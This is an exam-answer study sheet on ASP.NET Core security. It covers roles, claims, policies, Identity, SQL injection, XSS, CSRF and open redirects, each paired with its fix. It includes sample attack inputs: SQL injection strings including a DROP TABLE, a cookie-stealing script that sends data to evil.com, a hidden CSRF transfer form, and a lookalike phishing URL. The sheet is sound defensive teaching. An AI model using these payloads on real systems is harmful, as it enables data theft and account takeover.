# Unit 8 (Securing applications): exam answers only

No concepts here, only **what to write**. Every Unit 8 question from 2078–2082 plus the model paper, with the answer ready to reproduce. For explanations, see [Unit 8 notes](../../Unit-8-Security/7-hands-on-notes.md).

**Priority:** 🔴 asked almost every year · 🟠 asked 2–3 times · 🟢 asked once or only in the model paper.

---

## How to score from this unit

Unit 8 appears in **every paper**, usually as 1–2 short questions (5–10 marks), sometimes as part of a long one.

| Topic | Years asked | Priority |
|---|---|---|
| **A web attack** (SQL injection, XSS, CSRF, open redirect) | 78, 79, 80, 81, 82 | 🔴 |
| **Roles, claims, policies** + `[Authorize]` | 79, 80, 81, 82 (4 years running) | 🔴 |
| ASP.NET Core Identity | model paper only | 🟢 |

**The trick:** learn **one table** (the four attacks) and **one block** (roles/claims/policies). Every Unit 8 question is a slice of those two.

**Marks come from:** a 2-line definition → a table or step trace → a few lines of code (the vulnerable line and the fixed line) → 3–4 defence points.

---

## Part 1: Roles, claims and policies 🔴 (learn this first)

### Step 1: authentication vs authorization (the opening line of every answer)

| | Authentication | Authorization |
|---|---|---|
| Question | **Who are you?** | **What may you do?** |
| Order | first | second |
| Checked with | password, OTP, token | roles, claims, policies |
| ASP.NET Core | `app.UseAuthentication()` | `app.UseAuthorization()` + `[Authorize]` |
| Failure | **401 Unauthorized** (log in first) | **403 Forbidden** (logged in, but not allowed) |

**Example:** at an exam hall, showing your admit card is **authentication** (you are Ram, roll 21). The invigilator checking that roll 21 belongs in **this room** is **authorization**.

### Step 2: the three words, one person

Take Sita, a teacher at the college:

| Term | Definition | Sita's example |
|---|---|---|
| **Role** | a **group** the user belongs to | `Teacher`, `Admin` |
| **Claim** | a **name–value fact** about the user | `Department = HR`, `DateOfBirth = 1990-04-02` |
| **Policy** | a **named rule** built from roles, claims or custom logic | `"HROnly"`: must have the claim `Department = HR` |

**Analogy:** role = the **colour of your badge** (staff / visitor); claims = **the details printed on your ID card**; policy = **the rule at the door** ("HR staff only").

### Step 3: assign roles and claims (with Identity)

```csharp
// create the role once
await roleManager.CreateAsync(new IdentityRole("Admin"));

// give a user a role and a claim
IdentityUser? user = await userManager.FindByEmailAsync("sita@college.edu");
await userManager.AddToRoleAsync(user, "Admin");                          // role
await userManager.AddClaimAsync(user, new Claim("Department", "HR"));     // claim
```

`RoleManager` creates roles, and `UserManager` attaches roles and claims to users. When Sita logs in, her roles and claims go into her login cookie.

### Step 4: define policies (once, in Program.cs)

```csharp
builder.Services.AddAuthorization(options =>
{
    options.AddPolicy("AdminOnly", policy => policy.RequireRole("Admin"));             // role-based
    options.AddPolicy("HROnly", policy => policy.RequireClaim("Department", "HR"));    // claim-based
});
```

### Step 5: use them on controllers and actions

| Attribute | Meaning |
|---|---|
| `[Authorize]` | must be **logged in** |
| `[Authorize(Roles = "Admin")]` | must be in role Admin |
| `[Authorize(Roles = "Admin,Teacher")]` | Admin **or** Teacher |
| `[Authorize(Policy = "HROnly")]` | the policy must pass |
| `[AllowAnonymous]` | **anyone**, even if the controller has `[Authorize]` |

```csharp
[Authorize(Policy = "HROnly")]
public IActionResult Salary()
{
    return View();
}
```

### Step 6: roles vs policies (the comparison)

| Roles | Policies |
|---|---|
| check **group membership** only | check roles, claims **or any custom logic** |
| `[Authorize(Roles = "Admin")]` | `[Authorize(Policy = "HROnly")]` |
| role names repeated on many actions | rule written **once** in `Program.cs`, by name |
| changing the rule = edit every attribute | changing the rule = edit one policy |
| simple, coarse-grained | flexible, fine-grained |
| can't express "age ≥ 18" | can (`RequireAssertion`) |

---

## Part 2: The four attacks 🔴 (draw this table in any "vulnerabilities" answer)

| Attack | Root cause | What the attacker gets | Defence in ASP.NET Core |
|---|---|---|---|
| **SQL injection** | user input **joined into SQL** | reads, changes or deletes data; logs in without a password | **parameters**, EF Core LINQ |
| **XSS** | user input **printed into HTML without encoding** | runs JavaScript in other users' browsers, stealing cookies | Razor `@` **encoding**; never `Html.Raw` on user input |
| **CSRF** | the browser **sends cookies automatically** | makes a logged-in user perform an action | **anti-forgery token**, `[ValidateAntiForgeryToken]` |
| **Open redirect** | **redirecting to a URL from the request** unchecked | a trusted link that lands on a phishing site | `Url.IsLocalUrl`, `LocalRedirect` |

**Pattern to mention:** SQL injection and XSS are both **"data treated as code"**. CSRF and open redirect are **"trusting the request too much"**.

---

## Part 3: The past questions, with answers

### 2082 B12 (part) 🔴: *Code so that an admin role can create, update and delete any article.*

```csharp
using Microsoft.AspNetCore.Authorization;

[Authorize(Roles = "Admin")]                 // every action below needs the Admin role
public class ArticleController : Controller
{
    [AllowAnonymous]                         // anyone may read the list
    public IActionResult Index()
    {
        return View();
    }

    public IActionResult Create()
    {
        return View();
    }

    [HttpPost]
    [ValidateAntiForgeryToken]
    public IActionResult Create(Article article)
    {
        // save article
        return RedirectToAction("Index");
    }

    public IActionResult Edit(int id)
    {
        return View();
    }

    [HttpPost]
    [ValidateAntiForgeryToken]
    public IActionResult Delete(int id)
    {
        // delete article
        return RedirectToAction("Index");
    }
}
```

Explain in one line: *`[Authorize(Roles = "Admin")]` on the controller protects every action; a non-admin gets **403 Forbidden** (or the access denied page); `[AllowAnonymous]` opens the read-only list.* Then add Steps 3–4 from Part 1 (create the role, add the user to it, or define an `AdminOnly` policy).

---

### 2081 B8 (part) 🔴: *Roles vs policies.*

Write the definitions from **Step 2** and the table from **Step 6**, then one line of code for each:

```csharp
[Authorize(Roles = "Admin")]              // role-based
[Authorize(Policy = "HROnly")]            // policy-based (defined in Program.cs)
```

---

### 2080 B8 (part) 🔴: *Define claim and policy for authorization.*

> *A **claim** is a name–value pair that states a fact about the user, such as `Department = HR` or `DateOfBirth = 1990-04-02`. It is stored with the user and placed in the login cookie.*
>
> *A **policy** is a named authorization rule, registered once in `Program.cs`, made of requirements on roles, claims or custom logic. Controllers apply it with `[Authorize(Policy = "Name")]`.*

```csharp
// claim
await userManager.AddClaimAsync(user, new Claim("Department", "HR"));

// policy
builder.Services.AddAuthorization(options =>
{
    options.AddPolicy("HROnly", policy => policy.RequireClaim("Department", "HR"));
});

// use
[Authorize(Policy = "HROnly")]
public IActionResult Salary() { return View(); }
```

---

### 2079 B4 🔴: *Assigning roles, claims and policies, with example.*

Write **Part 1, Steps 2 → 5** in order:
1. the three definitions with Sita's example (Step 2)
2. assigning: `roleManager.CreateAsync`, `userManager.AddToRoleAsync`, `userManager.AddClaimAsync` (Step 3)
3. defining policies with `AddPolicy` (Step 4)
4. using `[Authorize(Roles = …)]` and `[Authorize(Policy = …)]` (Step 5)

---

### 2080 B7 🔴: *How SQL injection can occur, with a scenario.*

> *SQL injection is an attack where malicious SQL is typed into an input field and executed by the database, because the application builds the SQL by joining user input into the query string.*

**Scenario: a login form.**

```csharp
// VULNERABLE: input is glued into the SQL
string sql = "SELECT * FROM Users WHERE Username = '" + username + "' AND Password = '" + password + "'";
```

The attacker types this as the username: `' OR '1'='1' --`

```sql
SELECT * FROM Users WHERE Username = '' OR '1'='1' --' AND Password = 'xyz'
```

| Piece | Effect |
|---|---|
| `'` | closes the opening quote |
| `OR '1'='1'` | always true, so every row matches |
| `--` | comments out the password check |

**Result:** the attacker logs in **without a password**. Worse input: `'; DROP TABLE Users; --` deletes the table.

---

### 2078 B10 🔴: *Preventing SQL injection, with example.*

**Fix: a parameterised query.** The SQL is sent with placeholders; the values travel separately as **data**, never as SQL.

```csharp
SqlCommand cmd = new SqlCommand("SELECT * FROM Users WHERE Username = @user AND Password = @pass", con);
cmd.Parameters.AddWithValue("@user", username);
cmd.Parameters.AddWithValue("@pass", password);
```

Now the database looks for a user literally named `' OR '1'='1' --`. None exists, so the login fails.

**Other defences:**
1. **EF Core / LINQ:** `db.Users.Where(u => u.Username == username)` is parameterised automatically
2. **Validate input** (length, allowed characters)
3. **Least privilege:** the app's DB account can't `DROP` tables
4. **Don't show raw DB errors** to users
5. **Stored procedures** with parameters
6. **Hash passwords**, so a leak doesn't expose them

---

### 2079 B5 (part) 🟠: *Problems that lead to SQL injection.*

| Problem | Why it matters |
|---|---|
| building SQL by **string concatenation** | the root cause: input becomes SQL code |
| **no input validation** | anything reaches the query |
| DB account with **too many rights** (`sa`, `db_owner`) | injection can drop tables |
| **detailed error messages** shown to users | the attacker learns table and column names |
| **dynamic SQL** inside stored procedures (`EXEC(@sql)`) | the procedure is injectable too |
| **plain-text passwords** in the table | one injection leaks every password |

---

### 2078 A2 (part, long) 🟠: *Program showing SQL injection.*

```csharp
using Microsoft.Data.SqlClient;

public static bool LoginUnsafe(string username, string password)
{
    SqlConnection con = new SqlConnection(cs);
    con.Open();
    // ❌ VULNERABLE
    string sql = "SELECT COUNT(*) FROM Users WHERE Username = '" + username + "' AND Password = '" + password + "'";
    SqlCommand cmd = new SqlCommand(sql, con);
    int count = Convert.ToInt32(cmd.ExecuteScalar());
    con.Close();
    return count > 0;
}

public static bool LoginSafe(string username, string password)
{
    SqlConnection con = new SqlConnection(cs);
    con.Open();
    // ✅ SAFE: parameters
    SqlCommand cmd = new SqlCommand("SELECT COUNT(*) FROM Users WHERE Username = @u AND Password = @p", con);
    cmd.Parameters.AddWithValue("@u", username);
    cmd.Parameters.AddWithValue("@p", password);
    int count = Convert.ToInt32(cmd.ExecuteScalar());
    con.Close();
    return count > 0;
}

// LoginUnsafe("' OR '1'='1' --", "anything")  → true   (attack works)
// LoginSafe("' OR '1'='1' --", "anything")    → false  (attack fails)
```

Then add the **SQL trace** from 2080 B7 and the **defence list** from 2078 B10.

---

### 2082 B9 🔴: *How ASP.NET Core defends against XSS through output encoding.*

> *XSS (Cross-Site Scripting) is an attack where a malicious script is injected into a page and runs in other users' browsers, typically to steal cookies or session data.*

**Case:** an attacker saves a student whose name is `<script>alert('hacked')</script>`. Every user who opens the student list would run that script.

**The defence: output encoding.** Razor **HTML-encodes** every `@` expression before writing it:

| Character | Becomes |
|---|---|
| `<` | `&lt;` |
| `>` | `&gt;` |
| `"` | `&quot;` |
| `'` | `&#x27;` |
| `&` | `&amp;` |

```html
<p>@student.Name</p>              ✅ sends &lt;script&gt;… → shown as text, not run
<p>@Html.Raw(student.Name)</p>    ❌ sends <script>…       → the script RUNS
```

**Points:**
1. Razor's `@` encodes **automatically**: safe by default
2. **Never use `Html.Raw`** on user input
3. Encode in C# code with `HtmlEncoder`, `JavaScriptEncoder`, `UrlEncoder`
4. **`HttpOnly` cookies:** scripts can't read `document.cookie`
5. **Content-Security-Policy** header blocks inline scripts
6. Validate input

(Laravel twin: `{{ $x }}` = `@x`, encoded; `{!! $x !!}` = `@Html.Raw(x)`, raw.)

---

### 2079 A2 (part, long) 🟠: *Vulnerabilities in web applications. XSS attack case.*

1. **Definition:** *A web application vulnerability is a weakness that lets an attacker make the app act against its users or owner.*
2. **Draw the four-attacks table** (Part 2). Also name: broken authentication, broken access control, sensitive data exposure, security misconfiguration.
3. **XSS case (stored XSS):** the college site lets students comment on notices. The attacker posts:
   ```html
   <script>fetch('https://evil.com/steal?c=' + document.cookie)</script>
   ```
   If comments are printed without encoding, every student who opens the notice sends their session cookie to the attacker, who can then act as them.
4. **Prevention:** the encoding table and points from 2082 B9.

**XSS types (one line each):** **stored** (saved in the DB, shown to everyone), **reflected** (in a URL, echoed back once), **DOM-based** (only in client-side JavaScript).

---

### 2080 B12 (short note) 🟠: *Cross-site request forgery.*

> *CSRF is an attack that tricks a logged-in user's browser into sending an unwanted request to a site where they are authenticated. It works because the browser attaches that site's cookies automatically, so the request looks genuine.*

**Scenario:**
```
1. You log in to bank.com           → the browser stores the login cookie
2. In another tab you open evil.com, which contains a hidden auto-submitting form:
   <form action="https://bank.com/transfer" method="post">
       <input type="hidden" name="to" value="attacker" />
       <input type="hidden" name="amount" value="50000" />
   </form>
3. The browser sends the POST to bank.com WITH your cookie
4. bank.com sees a logged-in user → transfers the money
```

**Defence: the anti-forgery token.**
- The server puts a secret random token in each form: `<input type="hidden" name="__RequestVerificationToken" value="CfDJ8…" />` (the `<form asp-…>` tag helper adds it automatically)
- `[ValidateAntiForgeryToken]` on the POST action checks it and rejects the request (400) if it's missing or wrong
- evil.com **can't read** your bank page, so it can't know the token

```csharp
[HttpPost]
[ValidateAntiForgeryToken]
public IActionResult Transfer(TransferModel model) { ... }
```

**Other defences:** `SameSite` cookies (Lax/Strict), and never change data with a GET request.

(Laravel twin: `@csrf` + the `VerifyCsrfToken` middleware, which gives 419 on failure.)

---

### 2081 B11 (part), 2078 B4 (part), 2078 B12 🟠: *Open redirect attacks.*

> *An open redirect is a vulnerability where an application redirects to a URL taken from user input (such as `returnUrl`) without checking it, so attackers can send users from a trusted site to a malicious one, usually for phishing.*

**Attack, step by step:**
1. The attacker emails: `https://yourcollege.edu/Account/Login?returnUrl=https://yourco11ege.edu/login` (note **11** instead of **ll**)
2. The link starts with the real site, so the victim trusts it and logs in
3. The app runs `return Redirect(returnUrl);` and sends the victim to the fake site
4. The fake page says "session expired, log in again". The victim retypes their password, and **the attacker gets it**

```csharp
// ❌ VULNERABLE
return Redirect(returnUrl);

// ✅ SAFE 1: check, then fall back
if (Url.IsLocalUrl(returnUrl))
{
    return Redirect(returnUrl);
}
return RedirectToAction("Index", "Home");

// ✅ SAFE 2
return LocalRedirect(returnUrl);       // throws if the URL is not local
```

| URL | `Url.IsLocalUrl` |
|---|---|
| `/Student/Edit/5` | ✅ true |
| `https://yourco11ege.edu/login` | ❌ false |
| `//evil.com` | ❌ false |

---

### Model B12 🟢: *ASP.NET Core Identity: adding authentication and configuring services.*

> *ASP.NET Core Identity is a membership system that stores users, password hashes and roles in the database (via EF Core) and provides `UserManager` (users, passwords, roles, claims), `SignInManager` (login and logout) and `RoleManager` (roles).*

**Steps:**
1. Install `Microsoft.AspNetCore.Identity.EntityFrameworkCore` (+ the SQL Server provider)
2. The DbContext inherits `IdentityDbContext<IdentityUser>`
3. Register the services in `Program.cs`:
   ```csharp
   builder.Services.AddDbContext<AppDbContext>(options =>
       options.UseSqlServer(builder.Configuration.GetConnectionString("Default")));
   builder.Services.AddIdentity<IdentityUser, IdentityRole>()
       .AddEntityFrameworkStores<AppDbContext>()
       .AddDefaultTokenProviders();
   ```
4. Middleware, in this order: `app.UseAuthentication();` then `app.UseAuthorization();`
5. Create the tables: `dotnet ef migrations add Identity`, then `dotnet ef database update`
6. Use `UserManager.CreateAsync` (register) and `SignInManager.PasswordSignInAsync` (login) in an `AccountController`; protect pages with `[Authorize]`

---

## If they ask something new

| Likely question | What to write |
|---|---|
| **Authentication vs authorization** | the table in Part 1, Step 1 (401 vs 403, exam-hall example) |
| **Cookie authentication** | after login the server issues an encrypted auth cookie (`HttpOnly`); the browser sends it with each request; `UseAuthentication()` reads it and fills `User`; `[Authorize]` checks it. Setup: `AddAuthentication(CookieAuthenticationDefaults.AuthenticationScheme).AddCookie(…)` |
| **HTTPS / HSTS** | `app.UseHttpsRedirection()` sends HTTP requests to HTTPS; `app.UseHsts()` adds the `Strict-Transport-Security` header so the browser uses only HTTPS for that site. Protects data in transit (passwords, cookies) |
| **OWASP Top 10 / other vulnerabilities** | broken access control (`[Authorize]` + ownership checks), broken authentication (password rules, lockout, 2FA), sensitive data exposure (hashing, HTTPS), security misconfiguration (no detailed errors in production: `UseExceptionHandler`), injection, XSS |
| **`[Authorize]` on a controller vs an action** | on the controller = every action protected (secure by default); open single actions with `[AllowAnonymous]` |
| **Middleware order** | `UseRouting` → `UseAuthentication` → `UseAuthorization` → endpoints; swapping the two auth lines leaves `User` empty, so every check fails |

---

## Last-minute card

- **AuthN** = who you are (**401**). **AuthZ** = what you may do (**403**). Order: `UseAuthentication` → `UseAuthorization`.
- **Role** = group (Admin). **Claim** = fact (Department = HR). **Policy** = named rule in `Program.cs` (`AddPolicy`, `RequireRole`, `RequireClaim`).
- **Assign:** `roleManager.CreateAsync`, `userManager.AddToRoleAsync`, `userManager.AddClaimAsync`.
- **Use:** `[Authorize]`, `[Authorize(Roles = "Admin")]`, `[Authorize(Policy = "HROnly")]`, `[AllowAnonymous]`. `"A,B"` = A **or** B.
- **Roles vs policies:** group-only and repeated vs any rule, defined once, flexible.
- **SQL injection:** `' OR '1'='1' --`; fix = **parameters** (`@name`), EF Core, least privilege.
- **XSS:** `<script>` runs in other users' browsers; fix = Razor `@` encoding (`<` → `&lt;`), never `Html.Raw`, `HttpOnly`.
- **CSRF:** another site posts with your cookies; fix = **anti-forgery token** + `[ValidateAntiForgeryToken]`, `SameSite`.
- **Open redirect:** `Redirect(returnUrl)` to a phishing site; fix = `Url.IsLocalUrl` / `LocalRedirect`.
